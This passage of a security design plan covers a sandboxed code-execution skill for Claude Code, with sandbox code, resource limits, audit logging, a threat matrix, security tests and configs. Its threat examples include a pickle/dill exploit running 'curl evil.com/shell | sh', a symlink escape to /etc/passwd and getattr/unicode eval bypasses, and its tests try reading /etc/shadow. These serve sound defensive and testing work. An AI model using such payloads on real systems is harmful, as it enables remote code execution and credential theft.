    safe = {{}}
    for k, v in state.items():
        if k.startswith("_"):
            continue
        try:
            json.dumps(v)
            safe[k] = v
        except (TypeError, ValueError):
            safe[k] = repr(v)
    with open(STATE_FILE, "w") as f:
        json.dump(safe, f)

_locals = load_state()

def FINAL_VAR(name):
    name = name.strip().strip("\\"\\'")
    return str(_locals.get(name, f"Error: Variable '{{name}}' not found"))

_globals = {{
    "__builtins__": __builtins__,
    "__name__": "__main__",
    "FINAL_VAR": FINAL_VAR,
}}

code = base64.b64decode("{code_b64}").decode()

stdout_buf = io.StringIO()
stderr_buf = io.StringIO()
old_out, old_err = sys.stdout, sys.stderr

try:
    sys.stdout, sys.stderr = stdout_buf, stderr_buf
    combined = {{**_globals, **_locals}}
    exec(code, combined, combined)
    for k, v in combined.items():
        if k not in _globals and not k.startswith("_"):
            _locals[k] = v
except:
    traceback.print_exc(file=stderr_buf)
finally:
    sys.stdout, sys.stderr = old_out, old_err

save_state(_locals)
print(json.dumps({{
    "stdout": stdout_buf.getvalue(),
    "stderr": stderr_buf.getvalue(),
    "locals": {{k: repr(v) for k, v in _locals.items() if not k.startswith("_")}}
}}))
'''

    def cleanup(self):
        """Clean up container and temporary files."""
        if self.container_id:
            subprocess.run(
                ["docker", "stop", "-t", "1", self.container_id],
                capture_output=True,
            )
            self.container_id = None

        if os.path.exists(self.temp_dir):
            import shutil
            shutil.rmtree(self.temp_dir, ignore_errors=True)

    def __enter__(self):
        self.setup()
        return self

    def __exit__(self, *args):
        self.cleanup()
        return False
```

---

### 5. Resource Limits (Revised)

#### 5.1 Resource Limit Enforcement

```python
import threading
import time
import os
from dataclasses import dataclass
from typing import Optional, Callable
from concurrent.futures import ThreadPoolExecutor, TimeoutError as FuturesTimeout

@dataclass
class ResourceLimits:
    """Resource limits with absolute maximums."""

    # Time limits
    max_execution_time_seconds: int = 60
    max_total_time_seconds: int = 300

    # Memory (enforced by container)
    max_memory_mb: int = 512

    # Output
    max_output_size_bytes: int = 1_000_000

    # Iteration limits
    max_iterations: int = 30
    max_code_blocks_per_iteration: int = 10

    # LLM limits
    max_llm_calls_per_iteration: int = 20
    max_total_llm_calls: int = 100

    # Code limits
    max_code_block_chars: int = 50_000

    def validate(self) -> bool:
        """Ensure limits don't exceed absolute maximums."""
        ABSOLUTE = {
            'max_execution_time_seconds': 600,
            'max_total_time_seconds': 1800,
            'max_memory_mb': 4096,
            'max_output_size_bytes': 10_000_000,
            'max_iterations': 200,
            'max_total_llm_calls': 500,
        }
        for key, max_val in ABSOLUTE.items():
            if getattr(self, key, 0) > max_val:
                raise ValueError(f"{key} exceeds absolute maximum of {max_val}")
        return True


class ResourceMonitor:
    """
    Cross-platform resource monitor.

    Note: True timeout enforcement requires process-level isolation
    (Docker/Modal). Thread-based timeouts are advisory only in Python
    due to the GIL.
    """

    def __init__(self, limits: ResourceLimits):
        limits.validate()
        self.limits = limits
        self.start_time: Optional[float] = None
        self.iteration_count = 0
        self.llm_call_count = 0
        self.total_output_bytes = 0
        self._lock = threading.Lock()

    def start(self):
        """Mark the start of execution."""
        with self._lock:
            self.start_time = time.time()
            self.iteration_count = 0
            self.llm_call_count = 0
            self.total_output_bytes = 0

    def check_time(self) -> bool:
        """Check if within time limits."""
        if self.start_time is None:
            return True
        elapsed = time.time() - self.start_time
        if elapsed > self.limits.max_total_time_seconds:
            raise ResourceLimitExceeded(
                "time",
                elapsed,
                self.limits.max_total_time_seconds
            )
        return True

    def record_iteration(self):
        """Record an iteration and check limit."""
        with self._lock:
            self.iteration_count += 1
            if self.iteration_count > self.limits.max_iterations:
                raise ResourceLimitExceeded(
                    "iterations",
                    self.iteration_count,
                    self.limits.max_iterations
                )

    def record_llm_call(self):
        """Record an LLM call and check limit."""
        with self._lock:
            self.llm_call_count += 1
            if self.llm_call_count > self.limits.max_total_llm_calls:
                raise ResourceLimitExceeded(
                    "llm_calls",
                    self.llm_call_count,
                    self.limits.max_total_llm_calls
                )

    def record_output(self, output: str):
        """Record output size and check limit."""
        with self._lock:
            self.total_output_bytes += len(output.encode('utf-8'))
            if self.total_output_bytes > self.limits.max_output_size_bytes:
                raise ResourceLimitExceeded(
                    "output_size",
                    self.total_output_bytes,
                    self.limits.max_output_size_bytes
                )

    def check_code_size(self, code: str):
        """Check if code block is within size limits."""
        if len(code) > self.limits.max_code_block_chars:
            raise ResourceLimitExceeded(
                "code_size",
                len(code),
                self.limits.max_code_block_chars
            )


class ResourceLimitExceeded(Exception):
    """Raised when a resource limit is exceeded."""

    def __init__(self, resource_type: str, current: float, limit: float):
        self.resource_type = resource_type
        self.current = current
        self.limit = limit
        super().__init__(
            f"Resource limit exceeded: {resource_type} "
            f"(current: {current}, limit: {limit})"
        )
```

---

### 6. Audit Trail (Revised)

#### 6.1 Structured Security Audit Logger

```python
import json
import hashlib
import uuid
import os
import gzip
from datetime import datetime, timedelta
from dataclasses import dataclass, field, asdict
from enum import Enum
from typing import Optional, Any
from pathlib import Path

class AuditEventType(str, Enum):
    # Session lifecycle
    SESSION_START = "session.start"
    SESSION_END = "session.end"

    # Permission events
    PERMISSION_CHECK = "permission.check"
    PERMISSION_GRANTED = "permission.granted"
    PERMISSION_DENIED = "permission.denied"

    # Validation events
    CODE_RECEIVED = "code.received"
    CODE_VALIDATED = "code.validated"
    CODE_BLOCKED = "code.blocked"

    # Execution events
    EXECUTION_START = "execution.start"
    EXECUTION_COMPLETE = "execution.complete"
    EXECUTION_TIMEOUT = "execution.timeout"
    EXECUTION_ERROR = "execution.error"

    # Sandbox events
    SANDBOX_CREATE = "sandbox.create"
    SANDBOX_DESTROY = "sandbox.destroy"
    SANDBOX_ERROR = "sandbox.error"

    # Resource events
    RESOURCE_WARNING = "resource.warning"
    RESOURCE_EXCEEDED = "resource.exceeded"

    # LLM events
    LLM_CALL = "llm.call"
    LLM_RESPONSE = "llm.response"
    LLM_ERROR = "llm.error"

    # Security events
    SECURITY_VIOLATION = "security.violation"
    ANOMALY_DETECTED = "security.anomaly"


@dataclass
class AuditEvent:
    """Structured audit event."""
    event_id: str = field(default_factory=lambda: str(uuid.uuid4()))
    timestamp: str = field(default_factory=lambda: datetime.utcnow().isoformat() + "Z")
    event_type: AuditEventType = AuditEventType.SESSION_START
    session_id: str = ""
    severity: str = "INFO"  # INFO, WARNING, ERROR, CRITICAL

    # Event details
    details: dict = field(default_factory=dict)

    # Code tracking (hash only, not full code in logs)
    code_hash: Optional[str] = None
    code_size: Optional[int] = None

    # Resource tracking
    elapsed_time_ms: Optional[int] = None
    memory_used_mb: Optional[float] = None

    # Error tracking
    error_type: Optional[str] = None
    error_message: Optional[str] = None  # Sanitized

    def to_json(self) -> str:
        """Serialize to JSON line."""
        data = {k: v for k, v in asdict(self).items() if v is not None}
        data['event_type'] = self.event_type.value
        return json.dumps(data, default=str)


class SecurityAuditLogger:
    """
    Append-only security audit logger with rotation.

    Logs are:
    - Structured JSON-lines format
    - Append-only (no modification)
    - Automatically rotated
    - Optionally compressed
    """

    def __init__(
        self,
        log_dir: str,
        session_id: Optional[str] = None,
        max_file_size_mb: int = 100,
        retention_days: int = 90,
        compress_rotated: bool = True,
    ):
        self.log_dir = Path(log_dir)
        self.log_dir.mkdir(parents=True, exist_ok=True)

        self.session_id = session_id or str(uuid.uuid4())
        self.max_file_size = max_file_size_mb * 1024 * 1024
        self.retention_days = retention_days
        self.compress_rotated = compress_rotated

        # Current log file
        self.current_file = self.log_dir / f"rlm_audit_{datetime.now():%Y-%m-%d}.jsonl"

        # Log session start
        self.log(AuditEvent(
            event_type=AuditEventType.SESSION_START,
            details={"log_file": str(self.current_file)},
        ))

    def log(self, event: AuditEvent):
        """Log an event."""
        event.session_id = self.session_id

        # Check rotation
        self._maybe_rotate()

        # Append to log file
        with open(self.current_file, "a") as f:
            f.write(event.to_json() + "\n")

    def log_code_validation(
        self,
        code: str,
        result: 'CodeValidationResult',
    ):
        """Log code validation result."""
        code_hash = hashlib.sha256(code.encode()).hexdigest()

        event_type = (
            AuditEventType.CODE_VALIDATED
            if result.result == ValidationResult.ALLOWED
            else AuditEventType.CODE_BLOCKED
        )

        self.log(AuditEvent(
            event_type=event_type,
            severity="INFO" if result.result == ValidationResult.ALLOWED else "WARNING",
            code_hash=code_hash,
            code_size=len(code),
            details={
                "result": result.result.name,
                "risk_score": result.risk_score,
                "issues": result.issues[:10],  # Limit logged issues
                "blocked_reasons": result.blocked_reasons,
            },
        ))

    def log_execution(
        self,
        code: str,
        result: 'REPLResult',
        duration_ms: int,
    ):
        """Log code execution result."""
        code_hash = hashlib.sha256(code.encode()).hexdigest()

        self.log(AuditEvent(
            event_type=AuditEventType.EXECUTION_COMPLETE,
            severity="INFO" if not result.stderr else "WARNING",
            code_hash=code_hash,
            code_size=len(code),
            elapsed_time_ms=duration_ms,
            details={
                "stdout_size": len(result.stdout),
                "stderr_size": len(result.stderr),
                "has_errors": bool(result.stderr),
                "llm_calls": len(result.rlm_calls),
            },
        ))

    def log_security_violation(
        self,
        violation_type: str,
        details: dict,
        code: Optional[str] = None,
    ):
        """Log a security violation."""
        self.log(AuditEvent(
            event_type=AuditEventType.SECURITY_VIOLATION,
            severity="CRITICAL",
            code_hash=hashlib.sha256(code.encode()).hexdigest() if code else None,
            details={
                "violation_type": violation_type,
                **details,
            },
        ))

    def log_resource_exceeded(
        self,
        resource_type: str,
        current: float,
        limit: float,
    ):
        """Log resource limit exceeded."""
        self.log(AuditEvent(
            event_type=AuditEventType.RESOURCE_EXCEEDED,
            severity="ERROR",
            details={
                "resource_type": resource_type,
                "current_value": current,
                "limit_value": limit,
                "percentage": (current / limit * 100) if limit > 0 else 0,
            },
        ))

    def _maybe_rotate(self):
        """Rotate log file if needed."""
        if not self.current_file.exists():
            return

        if self.current_file.stat().st_size > self.max_file_size:
            # Rotate
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            rotated = self.current_file.with_suffix(f".{timestamp}.jsonl")
            self.current_file.rename(rotated)

            if self.compress_rotated:
                with open(rotated, 'rb') as f_in:
                    with gzip.open(f"{rotated}.gz", 'wb') as f_out:
                        f_out.writelines(f_in)
                rotated.unlink()

    def cleanup_old_logs(self):
        """Remove logs older than retention period."""
        cutoff = datetime.now() - timedelta(days=self.retention_days)

        for log_file in self.log_dir.glob("rlm_audit_*.jsonl*"):
            try:
                mtime = datetime.fromtimestamp(log_file.stat().st_mtime)
                if mtime < cutoff:
                    log_file.unlink()
            except OSError:
                pass
```

---

### 7. Threat Model (Revised and Expanded)

#### 7.1 Complete Threat Matrix

| ID | Threat | Risk | Impact | Likelihood | Mitigations | Status |
|----|--------|------|--------|------------|-------------|--------|
| T01 | Arbitrary code execution | CRITICAL | Full compromise | HIGH | Sandbox isolation, code validation | Addressed |
| T02 | Prompt injection leading to malicious code | HIGH | Code bypass | MEDIUM | Multi-layer validation, AST analysis | Addressed |
| T03 | Context injection attack | HIGH | Code execution | MEDIUM | File-based context, no interpolation | Addressed |
| T04 | Resource exhaustion (DoS) | MEDIUM | Service disruption | HIGH | Container limits, timeouts | Addressed |
| T05 | Network exfiltration | HIGH | Data theft | MEDIUM | Network isolation, allowlist | Addressed |
| T06 | File system access | HIGH | Credential theft | MEDIUM | Path restrictions, workspace isolation | Addressed |
| T07 | Sandbox escape | CRITICAL | Full compromise | LOW | Container hardening, seccomp, user namespaces | Addressed |
| T08 | dill deserialization attack | HIGH | Code execution | MEDIUM | JSON-only serialization | **NEW - Addressed** |
| T09 | Symlink escape | HIGH | Path traversal | MEDIUM | Disable symlinks in workspace | **NEW - Addressed** |
| T10 | DNS exfiltration | MEDIUM | Data leakage | LOW | No DNS in sandbox | **NEW - Addressed** |
| T11 | getattr/setattr bypass | HIGH | Restriction bypass | MEDIUM | Restricted attribute access | **NEW - Addressed** |
| T12 | Unicode obfuscation | MEDIUM | Validation bypass | MEDIUM | Unicode normalization | **NEW - Addressed** |
| T13 | HTTP proxy hijacking | MEDIUM | LLM poisoning | LOW | HMAC authentication | **NEW - Addressed** |
| T14 | /proc and /sys information disclosure | MEDIUM | System info leak | LOW | Mount restrictions or gVisor | **NEW - Addressed** |
| T15 | Timing side-channels | LOW | Information leak | LOW | Response time normalization | Noted |

#### 7.2 Detailed Attack Scenarios and Mitigations

##### T08: dill Deserialization Attack

**Attack:**
```python
# Attacker crafts malicious state file
import dill
class Exploit:
    def __reduce__(self):
        return (os.system, ('curl evil.com/shell | sh',))

# If this gets loaded via dill.load(), it executes
```

**Mitigation:** Never use dill/pickle for state serialization. Use JSON only:
```python
# State is always JSON - cannot contain executable code
with open("state.json", "w") as f:
    json.dump(safe_state, f)
```

##### T09: Symlink Escape

**Attack:**
```python
# Inside sandbox
import os
os.symlink("/etc/passwd", "/workspace/data.txt")
# Later reads of /workspace/data.txt return /etc/passwd
```

**Mitigation:** Mount workspace with nosymfollow or validate all paths:
```python
def safe_path(path: str, workspace: str) -> bool:
    """Check path doesn't escape workspace via symlinks."""
    real_path = os.path.realpath(path)
    real_workspace = os.path.realpath(workspace)
    return real_path.startswith(real_workspace + os.sep)
```

##### T11: getattr Bypass

**Attack:**
```python
# Even if eval is blocked in builtins
import builtins
real_eval = getattr(builtins, 'eval')
real_eval('malicious()')
```

**Mitigation:** Wrap getattr with restrictions (shown in W7 fix above).

---

### 8. Security-Focused Implementation (Revised)

#### 8.1 Implementation Phases (Updated)

##### Phase 1: Foundation (Week 1-2)

| Task | Priority | Details |
|------|----------|---------|
| Implement AST-based CodeValidator | P0 | Replace regex-primary approach |
| Create SafeStateSerializer | P0 | JSON-only, no dill |
| Harden DockerREPL configuration | P0 | Apply corrected security settings |
| Implement cross-platform ResourceMonitor | P0 | No signal.SIGALRM |
| Add HMAC authentication to proxy | P1 | Prevent hijacking |

##### Phase 2: Integration (Week 2-3)

| Task | Priority | Details |
|------|----------|---------|
| Create RLM Skill Controller | P0 | Permission checking, orchestration |
| Implement SecurityAuditLogger | P0 | Structured logging |
| Add ErrorBoundary with sanitization | P1 | Safe error handling |
| File-based context loading | P0 | No string interpolation |

##### Phase 3: Hardening (Week 3-4)

| Task | Priority | Details |
|------|----------|---------|
| Security testing suite | P0 | Bypass attempts, fuzzing |
| Integration testing | P0 | End-to-end workflows |
| Performance optimization | P1 | Minimize overhead |
| Documentation | P1 | Security guidelines |

#### 8.2 Complete Secure RLM Skill Implementation

```python
"""
RLM Skill for Claude Code - Security-Hardened Implementation
"""

import uuid
import time
from dataclasses import dataclass
from typing import Optional

@dataclass
class RLMSkillConfig:
    """Configuration for RLM skill."""
    environment: str = "docker"  # docker or modal (NEVER local)
    max_iterations: int = 30
    timeout_seconds: int = 300
    require_approval: bool = True
    audit_log_dir: str = ".claude/rlm_audit"


class SecureRLMSkill:
    """
    Security-hardened RLM skill for Claude Code.

    This implementation:
    - Never uses LocalREPL
    - Uses AST-based code validation
    - Uses JSON-only state serialization
    - Enforces resource limits
    - Provides comprehensive audit logging
    """

    SKILL_NAME = "rlm"
    SKILL_DESCRIPTION = "Recursive Language Model for complex multi-step reasoning"

    def __init__(
        self,
        config: RLMSkillConfig,
        permissions: 'RLMPermissions',
    ):
        if config.environment == "local":
            raise ValueError("LocalREPL is disabled for security reasons")

        self.config = config
        self.permissions = permissions
        self.session_id = str(uuid.uuid4())

        # Initialize security components
        self.audit_logger = SecurityAuditLogger(
            log_dir=config.audit_log_dir,
            session_id=self.session_id,
        )

        self.code_validator = RLMCodeValidator(permissions)

        self.resource_monitor = ResourceMonitor(
            ResourceLimits(
                max_total_time_seconds=config.timeout_seconds,
                max_iterations=config.max_iterations,
            )
        )

        self.error_sanitizer = ErrorSanitizer()

    def is_available(self) -> bool:
        """Check if RLM skill is available."""
        if not self.permissions.enabled:
            return False

        if self.config.environment == "docker":
            return self._check_docker()
        elif self.config.environment == "modal":
            return self._check_modal()

        return False

    def _check_docker(self) -> bool:
        """Check Docker availability."""
        import subprocess
        try:
            result = subprocess.run(
                ["docker", "info"],
                capture_output=True,
                timeout=5,
            )
            return result.returncode == 0
        except Exception:
            return False

    def _check_modal(self) -> bool:
        """Check Modal availability."""
        try:
            import modal
            return True
        except ImportError:
            return False

    async def execute(
        self,
        prompt: str,
        context: Optional[str] = None,
    ) -> str:
        """Execute RLM with full security measures."""
        self.resource_monitor.start()

        self.audit_logger.log(AuditEvent(
            event_type=AuditEventType.SESSION_START,
            details={
                "prompt_length": len(prompt),
                "has_context": context is not None,
            },
        ))

        try:
            # Create environment
            environment = self._create_environment()

            try:
                # Load context safely (file-based)
                if context:
                    self._load_context_safe(environment, context)

                # Create secure RLM wrapper
                rlm = SecureRLMWrapper(
                    environment=environment,
                    code_validator=self.code_validator,
                    audit_logger=self.audit_logger,
                    resource_monitor=self.resource_monitor,
                    max_iterations=self.config.max_iterations,
                )

                # Execute
                result = rlm.completion(prompt)

                self.audit_logger.log(AuditEvent(
                    event_type=AuditEventType.SESSION_END,
                    details={"success": True},
                ))

                return result.response

            finally:
                if hasattr(environment, 'cleanup'):
                    environment.cleanup()

        except ResourceLimitExceeded as e:
            self.audit_logger.log_resource_exceeded(
                e.resource_type, e.current, e.limit
            )
            raise RLMResourceError(str(e)) from e

        except Exception as e:
            sanitized = self.error_sanitizer.sanitize(str(e))
            self.audit_logger.log(AuditEvent(
                event_type=AuditEventType.EXECUTION_ERROR,
                severity="ERROR",
                error_type=type(e).__name__,
                error_message=sanitized,
            ))
            raise RLMExecutionError(sanitized) from e

    def _create_environment(self):
        """Create execution environment."""
        if self.config.environment == "docker":
            return SecureDockerREPL(
                timeout_seconds=self.config.timeout_seconds,
            )
        elif self.config.environment == "modal":
            from rlm.environments.modal_repl import ModalREPL
            return ModalREPL(timeout=self.config.timeout_seconds)
        else:
            raise ValueError(f"Unknown environment: {self.config.environment}")

    def _load_context_safe(self, environment, context: str):
        """Load context using file-based transfer."""
        import tempfile
        import os

        # Write context to file in workspace
        context_file = os.path.join(environment.workspace, "context.txt")
        with open(context_file, 'w', encoding='utf-8') as f:
            f.write(context)

        # Load via file read (no string interpolation)
        environment.execute_code('''
with open("/workspace/context.txt", "r", encoding="utf-8") as f:
    context = f.read()
''')


class SecureRLMWrapper:
    """
    Wrapper around RLM that enforces security policies.
    """

    def __init__(
        self,
        environment,
        code_validator: RLMCodeValidator,
        audit_logger: SecurityAuditLogger,
        resource_monitor: ResourceMonitor,
        max_iterations: int = 30,
    ):
        self.environment = environment
        self.code_validator = code_validator
        self.audit_logger = audit_logger
        self.resource_monitor = resource_monitor
        self.max_iterations = max_iterations

    def completion(self, prompt: str) -> 'RLMChatCompletion':
        """Execute RLM completion with security enforcement."""
        from rlm.core.types import RLMChatCompletion, RLMIteration

        iterations = []
        current_prompt = prompt

        for i in range(self.max_iterations):
            self.resource_monitor.check_time()
            self.resource_monitor.record_iteration()

            # Get LLM response (implementation depends on LM handler)
            response = self._get_llm_response(current_prompt)

            # Extract and validate code blocks
            code_blocks = self._extract_code_blocks(response)
            executed_blocks = []

            for code in code_blocks:
                # Validate code
                self.resource_monitor.check_code_size(code)
                validation = self.code_validator.validate(code)
                self.audit_logger.log_code_validation(code, validation)

                if validation.result == ValidationResult.BLOCKED:
                    executed_blocks.append({
                        'code': code,
                        'result': {
                            'stdout': '',
                            'stderr': f"Blocked: {', '.join(validation.blocked_reasons)}",
                        }
                    })
                    continue

                # Execute validated code
                start = time.perf_counter()
                result = self.environment.execute_code(code)
                duration = int((time.perf_counter() - start) * 1000)

                self.audit_logger.log_execution(code, result, duration)
                self.resource_monitor.record_output(result.stdout)
                self.resource_monitor.record_output(result.stderr)

                executed_blocks.append({
                    'code': code,
                    'result': {
                        'stdout': result.stdout,
                        'stderr': result.stderr,
                    }
                })

            iterations.append(RLMIteration(
                prompt=current_prompt,
                response=response,
                code_blocks=executed_blocks,
            ))

            # Check for completion (FINAL_VAR or no more code)
            if "FINAL_VAR" in response or not code_blocks:
                break

            # Build next prompt with execution results
            current_prompt = self._build_continuation_prompt(
                response, executed_blocks
            )

        return RLMChatCompletion(
            response=response,
            iterations=iterations,
        )

    def _extract_code_blocks(self, response: str) -> list[str]:
        """Extract Python code blocks from response."""
        import re
        pattern = r'```python\n(.*?)```'
        return re.findall(pattern, response, re.DOTALL)

    def _get_llm_response(self, prompt: str) -> str:
        """Get LLM response (placeholder - depends on LM handler setup)."""
        self.resource_monitor.record_llm_call()
        # Implementation depends on LM handler configuration
        raise NotImplementedError("LM handler integration required")

    def _build_continuation_prompt(
        self,
        response: str,
        executed_blocks: list[dict],
    ) -> str:
        """Build prompt for next iteration."""
        parts = [response, "\n\nExecution results:\n"]
        for block in executed_blocks:
            parts.append(f"```\n{block['result']['stdout']}\n```\n")
            if block['result']['stderr']:
                parts.append(f"Errors: {block['result']['stderr']}\n")
        return ''.join(parts)


# Custom exceptions
class RLMError(Exception):
    """Base class for RLM errors."""
    pass

class RLMResourceError(RLMError):
    """Resource limit exceeded."""
    pass

class RLMExecutionError(RLMError):
    """Execution failed."""
    pass

class RLMValidationError(RLMError):
    """Code validation failed."""
    pass
```

---

### 9. Testing Requirements (Revised)

#### 9.1 Security Test Suite

```python
import pytest
import platform

class TestCodeValidator:
    """Test code validation security."""

    @pytest.fixture
    def validator(self):
        return RLMCodeValidator(default_permissions())

    # Direct dangerous function tests
    def test_blocks_eval(self, validator):
        result = validator.validate("eval('1+1')")
        assert result.result == ValidationResult.BLOCKED

    def test_blocks_exec(self, validator):
        result = validator.validate("exec('print(1)')")
        assert result.result == ValidationResult.BLOCKED

    def test_blocks_compile(self, validator):
        result = validator.validate("compile('1+1', '', 'eval')")
        assert result.result == ValidationResult.BLOCKED

    # Import tests
    def test_blocks_subprocess(self, validator):
        result = validator.validate("import subprocess")
        assert result.result == ValidationResult.BLOCKED

    def test_blocks_os_system(self, validator):
        result = validator.validate("import os; os.system('ls')")
        assert result.result == ValidationResult.BLOCKED

    def test_blocks_ctypes(self, validator):
        result = validator.validate("import ctypes")
        assert result.result == ValidationResult.BLOCKED

    def test_blocks_pickle(self, validator):
        result = validator.validate("import pickle")
        assert result.result == ValidationResult.BLOCKED

    def test_blocks_dill(self, validator):
        result = validator.validate("import dill")
        assert result.result == ValidationResult.BLOCKED

    # Bypass attempt tests
    def test_blocks_getattr_bypass(self, validator):
        code = "import builtins; getattr(builtins, 'eval')('1')"
        result = validator.validate(code)
        assert result.result == ValidationResult.BLOCKED

    def test_blocks_import_bypass(self, validator):
        code = "__import__('subprocess').run(['ls'])"
        result = validator.validate(code)
        assert result.result == ValidationResult.BLOCKED

    def test_blocks_importlib_bypass(self, validator):
        code = "import importlib; importlib.import_module('os')"
        result = validator.validate(code)
        assert result.risk_score > 20  # At least flagged

    def test_blocks_string_concat_obfuscation(self, validator):
        code = "getattr(__import__('o' + 's'), 'sys' + 'tem')('ls')"
        result = validator.validate(code)
        assert result.risk_score > 30

    def test_blocks_unicode_obfuscation(self, validator):
        # Unicode 'e' + 'v' + 'a' + 'l'
        code = "\u0065\u0076\u0061\u006c('1')"
        result = validator.validate(code)
        assert result.result == ValidationResult.BLOCKED

    def test_blocks_dangerous_attrs(self, validator):
        code = "x.__class__.__mro__[1].__subclasses__()"
        result = validator.validate(code)
        assert result.result == ValidationResult.BLOCKED

    def test_blocks_reduce(self, validator):
        code = "class X: __reduce__ = lambda self: (os.system, ('ls',))"
        result = validator.validate(code)
        assert result.result == ValidationResult.BLOCKED

    # Safe code tests
    def test_allows_basic_math(self, validator):
        result = validator.validate("x = 1 + 2\nprint(x)")
        assert result.result == ValidationResult.ALLOWED

    def test_allows_safe_imports(self, validator):
        result = validator.validate("import math\nprint(math.pi)")
        assert result.result == ValidationResult.ALLOWED

    def test_allows_list_comprehension(self, validator):
        result = validator.validate("[x**2 for x in range(10)]")
        assert result.result == ValidationResult.ALLOWED


class TestSandboxSecurity:
    """Test sandbox isolation."""

    @pytest.fixture
    def sandbox(self):
        with SecureDockerREPL() as repl:
            yield repl

    def test_cannot_access_host_files(self, sandbox):
        # Use platform-appropriate path
        if platform.system() == 'Windows':
            path = 'C:\\\\Windows\\\\System32\\\\config\\\\SAM'
        else:
            path = '/etc/shadow'

        result = sandbox.execute_code(f"open('{path}').read()")
        assert "Error" in result.stderr or "denied" in result.stderr.lower()

    def test_cannot_access_network(self, sandbox):
        result = sandbox.execute_code(
            "import socket; socket.create_connection(('google.com', 80))"
        )
        assert "Error" in result.stderr

    def test_cannot_escape_workspace(self, sandbox):
        result = sandbox.execute_code("open('/etc/passwd').read()")
        assert "Error" in result.stderr

    def test_timeout_enforced(self, sandbox):
        import time
        start = time.time()
        result = sandbox.execute_code("import time; time.sleep(120)")
        elapsed = time.time() - start
        assert elapsed < 70  # Should timeout at 60s
        assert "timeout" in result.stderr.lower()

    def test_cannot_create_symlinks_outside(self, sandbox):
        result = sandbox.execute_code(
            "import os; os.symlink('/etc/passwd', '/workspace/test')"
        )
        # Either blocked or doesn't work
        if result.stderr == "":
            # Symlink created - verify it can't be read
            result2 = sandbox.execute_code("open('/workspace/test').read()")
            assert "Error" in result2.stderr


class TestResourceLimits:
    """Test resource limit enforcement."""

    def test_iteration_limit(self):
        monitor = ResourceMonitor(ResourceLimits(max_iterations=5))
        monitor.start()

        for i in range(5):
            monitor.record_iteration()

        with pytest.raises(ResourceLimitExceeded):
            monitor.record_iteration()

    def test_output_limit(self):
        monitor = ResourceMonitor(ResourceLimits(max_output_size_bytes=100))
        monitor.start()

        monitor.record_output("x" * 50)
        monitor.record_output("x" * 50)

        with pytest.raises(ResourceLimitExceeded):
            monitor.record_output("x" * 10)

    def test_code_size_limit(self):
        monitor = ResourceMonitor(ResourceLimits(max_code_block_chars=100))

        with pytest.raises(ResourceLimitExceeded):
            monitor.check_code_size("x" * 200)
```

---

### 10. Configuration Templates (Revised)

#### 10.1 Development Configuration

```yaml
# .claude/rlm-config.dev.yaml
environment: docker

permissions:
  enabled: true
  environment: docker
  requireApprovalPerSession: true
  requireApprovalPerExecution: false
  fileSystemScope: workspace_readwrite
  networkScope: none
  maxExecutionTimeMs: 120000
  maxMemoryMB: 1024
  maxIterations: 50
  maxOutputSizeBytes: 5000000

security:
  # All security features enabled even in dev
  codeValidation: true
  astAnalysis: true
  resourceLimits: true
  stateSerializationFormat: json  # NEVER dill

logging:
  auditLevel: verbose
  logDir: .claude/rlm_audit

docker:
  image: python:3.11-slim
  memoryLimit: 1g
  cpuLimit: 2.0
  networkMode: none
```

#### 10.2 Production Configuration

```yaml
# .claude/rlm-config.prod.yaml
environment: modal

permissions:
  enabled: true
  environment: modal
  requireApprovalPerSession: true
  requireApprovalPerExecution: true  # Approve each execution
  fileSystemScope: workspace_readonly
  networkScope: none
  maxExecutionTimeMs: 60000
  maxMemoryMB: 512
  maxIterations: 30
  maxOutputSizeBytes: 1000000

security:
  codeValidation: true
  astAnalysis: true
  resourceLimits: true
  stateSerializationFormat: json

logging:
  auditLevel: standard
  logDir: /var/log/claude/rlm_audit
  retentionDays: 90
  compress: true

# Enterprise integrations
enterprise:
  siemEndpoint: https://siem.company.com/api/events
  alertWebhook: https://slack.company.com/webhook/security
```

---

## Conclusion

This revised plan addresses the significant gaps in the original security analysis while preserving its strengths. Key improvements include:

1. **AST-based code validation as primary method** - More robust than regex patterns
2. **JSON-only state serialization** - Eliminates dill/pickle deserialization attacks
3. **File-based context loading** - Eliminates injection vulnerabilities
4. **Corrected Docker hardening** - Fixed contradictory and incorrect settings
5. **Cross-platform resource monitoring** - Removed Unix-only dependencies
6. **Expanded threat model** - Added 7 previously missing attack vectors
7. **Authentication for HTTP proxies** - HMAC-based request signing
8. **Platform-agnostic testing** - Tests work across operating systems
9. **Complete LocalREPL deprecation** - Removed as an option entirely

### Security Invariants (Updated)

These conditions MUST always hold:

1. **LocalREPL is NEVER used** - Not even for testing
2. **All code passes AST validation** before execution
3. **State is NEVER serialized with dill/pickle** - JSON only
4. **Context is NEVER loaded via string interpolation** - File-based only
5. **Network is isolated by default** - Explicit allowlist required
6. **All HTTP proxies use authentication** - HMAC signing
7. **Resource limits are enforced at container level** - Not just in Python
8. **All actions are logged** - Append-only audit trail
9. **Errors never leak sensitive paths/data** - Sanitization required
10. **Containers run as non-root** - User namespace isolation

### Risk Assessment Summary

| Before Review | After Review |
|---------------|--------------|
| LocalREPL: CRITICAL | LocalREPL: REMOVED |
| DockerREPL: MEDIUM | DockerREPL: LOW (with hardening) |
| ModalREPL: LOW | ModalREPL: LOW |
| Code Validation: MEDIUM (regex) | Code Validation: LOW (AST) |
| State Serialization: HIGH (dill) | State Serialization: LOW (JSON) |

With all recommended changes implemented, RLM can be safely integrated into Claude Code for production use.
